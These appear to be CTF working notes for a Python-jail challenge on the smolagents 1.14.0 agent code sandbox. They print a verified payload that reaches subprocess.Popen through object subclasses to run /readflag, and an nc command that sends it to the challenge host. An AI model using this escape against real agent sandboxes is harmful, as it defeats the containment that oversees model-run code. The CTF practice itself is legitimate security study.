# smolagents-old — smolagents 1.14.0 pyjail (SOLVED LOCALLY — replay and submit)
Win: `/readflag`. Local: `./scripts/runlocal.sh smolagents-old 17855`; the image ctf-smolagents-old is built.
VERIFIED payload (`challenges/smolagents-old/esc4.py`):
```
subs = type(1).mro()[-1].__subclasses__()
P = [c for c in subs if str(c) == "<class 'subprocess.Popen'>"][0]
P(['/readflag'])
```
Remote (TCP, base64 line, flag appears on stdout within ~5s):
`./scripts/withinst.py smolagents-old -- bash -c 'base64 -w0 challenges/smolagents-old/esc4.py | nc -q 8 $HOST $PORT'`
Submit: `python3 scripts/ycc.py submit smolagents-old 'flag{...}'`
